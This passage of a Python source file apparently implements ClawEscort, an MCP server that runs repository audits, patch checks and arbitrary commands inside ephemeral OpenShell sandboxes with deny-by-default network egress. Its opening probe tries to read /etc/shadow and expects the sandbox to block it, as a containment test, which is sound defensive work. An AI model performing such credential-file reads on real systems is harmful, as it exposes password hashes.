    open("/etc/shadow").read(16)
    fs_blocked = False
    fs_detail = "UNEXPECTED READ"
except Exception as e:
    fs_blocked = True
    fs_detail = f"{{type(e).__name__}}: {{e}}"[:160]
checks.append({{
    "vector": "read_etc_shadow_blocked",
    "category": "landlock_fs_read",
    "expected": "BLOCK",
    "actual": "BLOCK" if fs_blocked else "ALLOW",
    "passed": fs_blocked,
    "detail": fs_detail,
}})
print("CLAWESCORT_L7:" + json.dumps(checks))
'''
    b64 = base64.b64encode(probe_py.encode()).decode("ascii")
    res = _run_in_ephemeral_sandbox(
        f"printf '%s' '{b64}' | base64 -d | python3 -",
        policy_path=policy_path,
        sandbox_prefix="ce-l7",
    )
    checks: List[Dict[str, Any]] = []
    for line in res["output"].splitlines():
        if line.startswith("CLAWESCORT_L7:"):
            checks = json.loads(line.split("CLAWESCORT_L7:", 1)[1])
            break
    passed = sum(1 for c in checks if c.get("passed"))
    return {
        "sandbox": res["sandbox"],
        "policy": res["policy"],
        "elapsed_s": res["elapsed_s"],
        "score": f"{passed}/{len(checks)}",
        "all_passed": len(checks) == 5 and passed == 5,
        "checks": checks,
    }


def _pack_repo_tar(repo_dir: Path) -> Path:
    with tempfile.NamedTemporaryFile(suffix=".tar.gz", delete=False) as tf:
        tar_path = Path(tf.name)
    with tarfile.open(tar_path, "w:gz") as tar:
        for item in sorted(repo_dir.iterdir()):
            if item.name in {".git", "__pycache__", ".venv", "node_modules"}:
                continue
            tar.add(item, arcname=item.name)
    return tar_path


MAX_OUTPUT_CHARS = 32_768


def _truncate_output(text: str) -> str:
    if len(text) <= MAX_OUTPUT_CHARS:
        return text
    dropped = len(text) - MAX_OUTPUT_CHARS
    return text[:MAX_OUTPUT_CHARS] + f"\n... [truncated {dropped} chars]"


def tool_escort_audit_repo(
    repo_path: str,
    test_cmd: str = "python3 -m unittest -v",
    policy_path: Path = DEFAULT_POLICY,
) -> Dict[str, Any]:
    if not isinstance(repo_path, str) or not repo_path.strip():
        return {"error": "repo_path must be a non-empty string"}
    if not isinstance(test_cmd, str) or not test_cmd.strip():
        return {"error": "test_cmd must be a non-empty string"}
    try:
        repo = Path(repo_path).expanduser().resolve()
        if not repo.is_dir():
            return {"error": f"repo_path not found: {repo}"}
    except OSError as e:
        return {"error": f"invalid repo_path: {e}"}

    injections = _scan_repo_for_injections(repo)
    tar_path = _pack_repo_tar(repo)
    name = f"ce-audit-{uuid.uuid4().hex[:6]}"
    t0 = time.monotonic()
    proc: Optional[subprocess.Popen[bytes]] = None
    try:
        try:
            proc = subprocess.Popen(
                [
                    OPENSHELL_BIN,
                    "sandbox",
                    "create",
                    "--name",
                    name,
                    "--from",
                    SANDBOX_IMAGE,
                    "--policy",
                    str(policy_path),
                    "--",
                    "sleep",
                    "120",
                ],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )
        except FileNotFoundError:
            return {"error": f"openshell executable not found: {OPENSHELL_BIN}"}
        ready = False
        for _ in range(30):
            _, out_ls, _ = _run([OPENSHELL_BIN, "sandbox", "list"], timeout=10)
            if any(name in ln and "Ready" in ln for ln in out_ls.splitlines()):
                ready = True
                break
            time.sleep(0.4)
        if not ready:
            return {"error": f"sandbox {name} did not become Ready in time"}

        # Upload tarball via `openshell sandbox upload` (no 128 KB argv limit!)
        rc_up, _, err_up = _run(
            [OPENSHELL_BIN, "sandbox", "upload", name, str(tar_path), "/tmp/repo.tar.gz"],
            timeout=60,
        )
        if rc_up != 0:
            return {"error": f"openshell sandbox upload failed: {err_up.strip()[:200]}"}

        exec_script = (
            "mkdir -p /tmp/work && tar -xzf /tmp/repo.tar.gz -C /tmp/work && cd /tmp/work && "
            f"({test_cmd}) 2>&1; rc=$?; echo \"CLAWESCORT_TEST_RC=$rc\"; exit 0"
        )
        _, out_ex, err_ex = _run(
            [OPENSHELL_BIN, "sandbox", "exec", name, "--", "sh", "-c", exec_script],
            timeout=90,
        )
        combined = (out_ex + ("\n" + err_ex if err_ex.strip() else "")).splitlines()
        test_rc = None
        out_lines = []
        for ln in combined:
            if ln.startswith("CLAWESCORT_TEST_RC="):
                test_rc = int(ln.split("=", 1)[1])
            else:
                out_lines.append(ln)
        return {
            "repo": str(repo),
            "sandbox": name,
            "policy": policy_path.name,
            "elapsed_s": round(time.monotonic() - t0, 2),
            "test_exit_code": test_rc,
            "tests_passed": test_rc == 0,
            "static_injection_warnings": injections,
            "test_output": _truncate_output("\n".join(out_lines)),
            "security_receipt": {
                "isolated_in_openshell": True,
                "network_egress": "deny-by-default (0 outbound endpoints)",
                "filesystem_boundary": "Landlock read-only root; writable /sandbox, /tmp, /dev/null only",
                "host_impact": "none (ephemeral sandbox destroyed on exit)",
            },
        }
    finally:
        tar_path.unlink(missing_ok=True)
        if proc is not None:
            proc.terminate()
            try:
                proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                proc.kill()
            _run([OPENSHELL_BIN, "sandbox", "delete", name], timeout=20)


def tool_escort_self_doctor(config_path: Optional[str] = None) -> Dict[str, Any]:
    """Audit ANY redacted openclaw.json inside an ephemeral zero-egress NVIDIA OpenShell sandbox."""
    if config_path is not None and not isinstance(config_path, str):
        return {"error": "config_path must be a string"}
    try:
        src_cfg = Path(config_path).expanduser().resolve() if config_path else (REPO_ROOT / "demo" / "broken-openclaw-config" / "openclaw.json")
        if not src_cfg.is_file():
            return {"error": f"config_path not found: {src_cfg}"}
    except OSError as e:
        return {"error": f"invalid config_path: {e}"}
    test_src = REPO_ROOT / "demo" / "broken-openclaw-config" / "test_openclaw_config.py"
    with tempfile.TemporaryDirectory() as td:
        staged = Path(td)
        shutil.copy2(src_cfg, staged / "openclaw.json")
        shutil.copy2(test_src, staged / "test_openclaw_config.py")
        res = tool_escort_audit_repo(str(staged), test_cmd="python3 -m unittest -v")
    res["config_path"] = str(src_cfg)
    return res


def tool_escort_apply_and_verify(
    repo_path: str,
    rel_file: str,
    old_text: str,
    new_text: str,
    test_cmd: str = "python3 -m unittest -v",
    commit_to_host: bool = False,
) -> Dict[str, Any]:
    """Apply a proposed code fix inside NVIDIA OpenShell first, verify tests pass, and optionally write back to host."""
    if not isinstance(repo_path, str) or not repo_path.strip():
        return {"error": "repo_path must be a non-empty string"}
    if not isinstance(rel_file, str) or not rel_file.strip():
        return {"error": "rel_file must be a non-empty string"}
    if not isinstance(old_text, str) or not old_text:
        return {"error": "old_text must be a non-empty string"}
    if not isinstance(new_text, str):
        return {"error": "new_text must be a string"}

    try:
        repo = Path(repo_path).expanduser().resolve()
        raw_target = repo / rel_file
        if raw_target.is_symlink():
            return {"error": f"refusing to patch symlink: {rel_file}"}
        target = raw_target.resolve()
        if not target.is_file() or repo not in target.parents:
            return {"error": f"invalid target file: {rel_file}"}
        with target.open("r", encoding="utf-8", newline="") as fh:
            orig = fh.read()
    except UnicodeDecodeError as e:
        return {"error": f"target file is not valid UTF-8 text: {e}"}
    except OSError as e:
        return {"error": f"unable to read target file: {e}"}
    if old_text not in orig:
        return {"error": "old_text not found in target file"}

    patched = orig.replace(old_text, new_text, 1)
    with tempfile.TemporaryDirectory() as td:
        staged = Path(td) / "repo"
        shutil.copytree(
            repo,
            staged,
            symlinks=True,
            ignore=shutil.ignore_patterns(".git", "__pycache__", ".venv", "node_modules"),
        )
        staged_target = staged / rel_file
        with staged_target.open("w", encoding="utf-8", newline="") as fh:
            fh.write(patched)
        audit = tool_escort_audit_repo(str(staged), test_cmd=test_cmd)

    written = False
    if audit.get("tests_passed") and commit_to_host and not raw_target.is_symlink():
        with target.open("w", encoding="utf-8", newline="") as fh:
            fh.write(patched)
        written = True
        if isinstance(audit.get("security_receipt"), dict):
            audit["security_receipt"]["host_impact"] = f"updated {rel_file} after passing OpenShell verification"

    audit["repo"] = str(repo)
    audit["patched_file"] = rel_file
    audit["verified_in_sandbox"] = bool(audit.get("tests_passed"))
    audit["committed_to_host"] = written
    return audit


# ---- Minimal JSON-RPC 2.0 MCP stdio server for OpenClaw ----

MCP_TOOLS = [
    {
        "name": "homelab_status",
        "description": "Read live homelab health (auto-uses lmice when installed, falls back to generic Linux checks). Supports anonymize=true for privacy-safe screen recording. Returns widget_code — ALWAYS pass widget_code to show_widget(title, widget_code, pin=true).",
        "inputSchema": {
            "type": "object",
            "properties": {
                "provider": {"type": "string", "enum": ["auto", "lmice", "linux"], "default": "auto"},
                "anonymize": {"type": "boolean", "default": False},
            },
            "additionalProperties": False,
        },
    },
    {
        "name": "homelab_triage_alert",
        "description": "Triage a real homelab alert (failed service, CVE, unpinned GitHub Actions, egress) inside an ephemeral NVIDIA OpenShell sandbox with Landlock + zero-egress (or JIT auto-revoked advisory lookup). Returns diagnosis, safe fix command, boundary proof, and widget_code — ALWAYS pass widget_code to show_widget(title, widget_code, pin=true).",
        "inputSchema": {
            "type": "object",
            "properties": {
                "alert_id": {"type": "string", "description": "Optional exact alert ID from homelab_status"},
                "query": {"type": "string", "description": "Optional search text (e.g. CVE ID, service name, actions)"},
                "allow_host": {"type": "string", "description": "Optional single HTTPS host unlocked read-only during triage and auto-revoked after"},
                "provider": {"type": "string", "enum": ["auto", "lmice", "linux"], "default": "auto"},
                "anonymize": {"type": "boolean", "default": False},
            },
            "additionalProperties": False,
        },
    },
    {
        "name": "homelab_naughty_elf_gauntlet",
        "description": "Run the 5-layer Clawmas Naughty Elf Gauntlet inside real NVIDIA OpenShell sandboxes (Landlock LSM, Providers v2 secretless creds, openshell/regex DLP, L7 read-only policy, zero-restart v1->v2->v3 auto-revoke). Returns measured verdicts + animated widget_code — ALWAYS pass widget_code to show_widget(title, widget_code, pin=true).",
        "inputSchema": {"type": "object", "properties": {}, "additionalProperties": False},
    },
    {
        "name": "escort_run",
        "description": "Run ANY arbitrary shell command (optionally inside any local repo, optionally with a temporary JIT read-only allow_host that auto-revokes) inside an ephemeral NVIDIA OpenShell sandbox. Returns real output + widget_code — ALWAYS pass widget_code to show_widget(title, widget_code, pin=true).",
        "inputSchema": {
            "type": "object",
            "properties": {
                "command": {"type": "string", "description": "Shell command to run inside the isolated OpenShell sandbox"},
                "repo_path": {"type": "string", "description": "Optional local repo directory to upload into /tmp/work"},
                "allow_host": {"type": "string", "description": "Optional single HTTPS host unlocked read-only during run and auto-revoked after"},
            },
            "required": ["command"],
            "additionalProperties": False,
        },
    },
    {
        "name": "escort_policy_status",
        "description": "Check NVIDIA OpenShell gateway mTLS status and ClawEscort strict policy lint.",
        "inputSchema": {"type": "object", "properties": {}, "additionalProperties": False},
    },
    {
        "name": "escort_secretless_proof",
        "description": "DEFAULT tool for 'run clawescort' or 'demo clawescort'. Proves OpenShell Providers v2 secretless credential injection (5/5) and returns widget_code — ALWAYS pass widget_code to show_widget(title, widget_code, pin=true).",
        "inputSchema": {"type": "object", "properties": {}, "additionalProperties": False},
    },
    {
        "name": "escort_dlp_redaction_proof",
        "description": "Send ANY custom payload_text (or a default sk-... sample) through openshell/regex supervisor middleware to verify live in-flight secret redaction to [REDACTED] + OCSF telemetry. Returns widget_code — ALWAYS pass widget_code to show_widget(title, widget_code, pin=true).",
        "inputSchema": {
            "type": "object",
            "properties": {
                "payload_text": {"type": "string", "description": "Optional custom text/JSON payload to test live redaction"}
            },
            "additionalProperties": False,
        },
    },
    {
        "name": "escort_autonomous_hotreload",
        "description": "Zero-restart NVIDIA OpenShell policy hot-reload + auto-revoke on one live sandbox (v1 strict zero-egress -> v2 read-only GET allowed while POST, external exfil, and Landlock /etc/shadow stay blocked -> v3 auto-revoked back to zero-egress, 7/7).",
        "inputSchema": {
            "type": "object",
            "properties": {
                "repo_slug": {"type": "string", "description": "Optional GitHub owner/repo to test L7 GET /repos/** (default: octocat/Hello-World)", "default": DEFAULT_TEST_REPO}
            },
            "additionalProperties": False,
        },
    },
    {
        "name": "escort_security_probe",
        "description": "Run a live 4-vector Landlock + zero-egress security proof inside an ephemeral NVIDIA OpenShell sandbox. Returns widget_code — ALWAYS pass widget_code to show_widget(title, widget_code, pin=true).",
        "inputSchema": {"type": "object", "properties": {}, "additionalProperties": False},
    },
    {
        "name": "escort_l7_probe",
        "description": "Run a live L7 HTTP method/path policy proof (GET /repos/** allowed, POST and /user blocked) inside an ephemeral NVIDIA OpenShell sandbox.",
        "inputSchema": {
            "type": "object",
            "properties": {
                "repo_slug": {"type": "string", "description": "Optional GitHub owner/repo (default: octocat/Hello-World)", "default": DEFAULT_TEST_REPO}
            },
            "additionalProperties": False,
        },
    },
    {
        "name": "escort_render_widget",
        "description": "Generate a self-contained animated HTML5 canvas widget (`widget_code`) ready for OpenClaw's native `show_widget` tool. Optionally runs a live OpenShell layer first (`run_layer`: secretless|dlp|hotreload|hostile).",
        "inputSchema": {
            "type": "object",
            "properties": {
                "title": {"type": "string", "default": "clawescort — NVIDIA OpenShell Shield"},
                "result": {"type": "object"},
                "run_layer": {"type": "string", "enum": ["secretless", "dlp", "hotreload", "hostile"]},
            },
            "additionalProperties": False,
        },
    },
    {
        "name": "escort_audit_repo",
        "description": "Audit and run tests on any local repository inside an ephemeral NVIDIA OpenShell sandbox (Landlock + zero network egress).",
        "inputSchema": {
            "type": "object",
            "properties": {
                "repo_path": {"type": "string", "description": "Local path to repository to audit"},
                "test_cmd": {"type": "string", "description": "Test command to execute inside OpenShell", "default": "python3 -m unittest -v"},
            },
            "required": ["repo_path"],
            "additionalProperties": False,
        },
    },
    {
        "name": "escort_apply_and_verify",
        "description": "Apply a proposed patch to a staged copy of a repo and verify tests pass inside an ephemeral NVIDIA OpenShell sandbox before touching the host (commit_to_host defaults to false).",
        "inputSchema": {
            "type": "object",
            "properties": {
                "repo_path": {"type": "string", "description": "Local path to repository"},
                "rel_file": {"type": "string", "description": "Relative file path inside repo to patch"},
                "old_text": {"type": "string", "description": "Exact existing text to replace"},
                "new_text": {"type": "string", "description": "Replacement text"},
                "test_cmd": {"type": "string", "description": "Test command to run inside OpenShell", "default": "python3 -m unittest -v"},
                "commit_to_host": {"type": "boolean", "description": "Only write back to host if sandbox tests pass", "default": False},
            },
            "required": ["repo_path", "rel_file", "old_text", "new_text"],
            "additionalProperties": False,
        },
    },
    {
        "name": "escort_self_doctor_audit",
        "description": "Audit any redacted openclaw.json configuration inside an ephemeral NVIDIA OpenShell sandbox (defaults to demo/broken-openclaw-config/openclaw.json).",
        "inputSchema": {
            "type": "object",
            "properties": {
                "config_path": {"type": "string", "description": "Optional path to a redacted openclaw.json file"}
            },
            "additionalProperties": False,
        },
    },
]


def _dispatch_tool(name: str, args: Dict[str, Any]) -> Dict[str, Any]:
    if name == "homelab_status":
        return _homelab.tool_homelab_status(
            provider=str(args.get("provider") or "auto"),
            anonymize=bool(args.get("anonymize", False)),
        )
    if name == "homelab_triage_alert":
        return _homelab.tool_homelab_triage_alert(
            alert_id=args.get("alert_id"),
            query=args.get("query"),
            allow_host=args.get("allow_host"),
            provider=str(args.get("provider") or "auto"),
            anonymize=bool(args.get("anonymize", False)),
        )
    if name == "homelab_naughty_elf_gauntlet":
        return _homelab.tool_homelab_naughty_elf_gauntlet()
    if name == "escort_policy_status":
        return tool_escort_policy_status()
    if name == "escort_security_probe":
        return tool_escort_security_probe()
    if name == "escort_secretless_proof":
        return tool_escort_secretless_proof()
    if name == "escort_run":
        return tool_escort_run(
            command=args["command"],
            repo_path=args.get("repo_path"),
            allow_host=args.get("allow_host"),
        )
    if name == "escort_dlp_redaction_proof":
        return tool_escort_dlp_redaction_proof(payload_text=args.get("payload_text"))
    if name == "escort_render_widget":
        return tool_escort_render_widget(
            title=args.get("title", "clawescort — NVIDIA OpenShell Shield"),
            result=args.get("result"),
            run_layer=args.get("run_layer"),
        )
    if name == "escort_l7_probe":
        return tool_escort_l7_probe(args.get("repo_slug", DEFAULT_TEST_REPO))
    if name == "escort_autonomous_hotreload":
        return tool_escort_autonomous_hotreload(args.get("repo_slug", DEFAULT_TEST_REPO))
    if name == "escort_self_doctor_audit":
        return tool_escort_self_doctor(args.get("config_path"))
    if name == "escort_audit_repo":
        return tool_escort_audit_repo(
            args["repo_path"], args.get("test_cmd", "python3 -m unittest -v")
        )
    if name == "escort_apply_and_verify":
        return tool_escort_apply_and_verify(
            args["repo_path"],
            args["rel_file"],
            args["old_text"],
            args["new_text"],
            args.get("test_cmd", "python3 -m unittest -v"),
            bool(args.get("commit_to_host", False)),
        )
    return {"error": f"unknown tool: {name}"}


def serve_mcp_stdio() -> None:
    for raw in sys.stdin:
        raw = raw.strip()
        if not raw:
            continue
        try:
            req = json.loads(raw)
        except json.JSONDecodeError:
            sys.stdout.write(json.dumps({"jsonrpc": "2.0", "id": None, "error": {"code": -32700, "message": "Parse error"}}) + "\n")
            sys.stdout.flush()
            continue
        if not isinstance(req, dict):
            sys.stdout.write(json.dumps({"jsonrpc": "2.0", "id": None, "error": {"code": -32600, "message": "Invalid Request"}}) + "\n")
            sys.stdout.flush()
            continue
        method = req.get("method", "")
        if "id" not in req or (isinstance(method, str) and method.startswith("notifications/")):
            continue
        req_id = req.get("id")
        raw_params = req.get("params")
        params = raw_params if isinstance(raw_params, dict) else {}

        if method == "initialize":
            resp = {
                "jsonrpc": "2.0",
                "id": req_id,
                "result": {
                    "protocolVersion": "2024-11-05",
                    "capabilities": {"tools": {}},
                    "serverInfo": {"name": "clawescort", "version": "0.1.0"},
                },
            }
        elif method == "tools/list":
            resp = {"jsonrpc": "2.0", "id": req_id, "result": {"tools": MCP_TOOLS}}
        elif method == "tools/call":
            raw_args = params.get("arguments")
            if raw_args is not None and not isinstance(raw_args, dict):
                result: Dict[str, Any] = {"error": "arguments must be an object"}
            else:
                try:
                    result = _dispatch_tool(params.get("name", ""), raw_args or {})
                except Exception as exc:
                    result = {"error": f"tool execution error: {exc}"}
            resp = {
                "jsonrpc": "2.0",
                "id": req_id,
                "result": {
                    "content": [{"type": "text", "text": json.dumps(result, indent=2)}],
                    "isError": "error" in result,
                },
            }
        else:
            resp = {
                "jsonrpc": "2.0",
                "id": req_id,
                "error": {"code": -32601, "message": f"Method not found: {method}"},
            }
        sys.stdout.write(json.dumps(resp) + "\n")
        sys.stdout.flush()


def main() -> int:
    ap = argparse.ArgumentParser(description="ClawEscort — OpenClaw + NVIDIA OpenShell MCP Server & CLI")
    ap.add_argument("--cli", choices=["status", "probe", "secretless", "dlp", "l7-probe", "hotreload", "run", "audit", "fix-demo", "homelab-status", "homelab-triage", "gauntlet"], help="Run a CLI action instead of MCP stdio server")
    ap.add_argument("--anonymize", action="store_true", help="Anonymize hostnames/usernames in homelab output")
    ap.add_argument("--query", help="Optional alert query for --cli homelab-triage")
    ap.add_argument("--allow-host", dest="allow_host", help="Optional single HTTPS host for --cli run or --cli homelab-triage (auto-revoked)")
    ap.add_argument("--repo", help="Repo path for --cli audit or --cli run")
    ap.add_argument("--cmd", default="python3 -m unittest -v", help="Command for --cli run or test command for --cli audit")
    args = ap.parse_args()

    if not args.cli:
        serve_mcp_stdio()
        return 0

    if args.cli == "status":
        out = tool_escort_policy_status()
    elif args.cli == "probe":
        out = tool_escort_security_probe()
    elif args.cli == "secretless":
        out = tool_escort_secretless_proof()
    elif args.cli == "dlp":
        out = tool_escort_dlp_redaction_proof()
    elif args.cli == "l7-probe":
        out = tool_escort_l7_probe()
    elif args.cli == "hotreload":
        out = tool_escort_autonomous_hotreload()
    elif args.cli == "run":
        out = tool_escort_run(command=args.cmd, repo_path=args.repo, allow_host=args.allow_host)
    elif args.cli == "homelab-status":
        out = _homelab.tool_homelab_status(anonymize=args.anonymize)
    elif args.cli == "homelab-triage":
        out = _homelab.tool_homelab_triage_alert(query=args.query, allow_host=args.allow_host, anonymize=args.anonymize)
    elif args.cli == "gauntlet":
        out = _homelab.tool_homelab_naughty_elf_gauntlet()
    elif args.cli == "audit":
        out = tool_escort_audit_repo(args.repo or str(REPO_ROOT / "demo" / "homelab-cve-alert"), args.cmd)
    elif args.cli == "fix-demo":
        out = tool_escort_apply_and_verify(
            str(REPO_ROOT / "demo" / "homelab-cve-alert"),
            "service_config.py",
            '    "image": "ghcr.io/homelab/media-proxy:latest",  # BUG 1: unpinned mutable tag\n    "min_tls_version": "1.1",  # BUG 2: vulnerable legacy TLS 1.1 fallback (CVE-2026-4412)',
            '    "image": "ghcr.io/homelab/media-proxy:v2.4.1",\n    "min_tls_version": "1.3",',
            commit_to_host=False,
        )
    else:
        return 2

    print(json.dumps(out, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
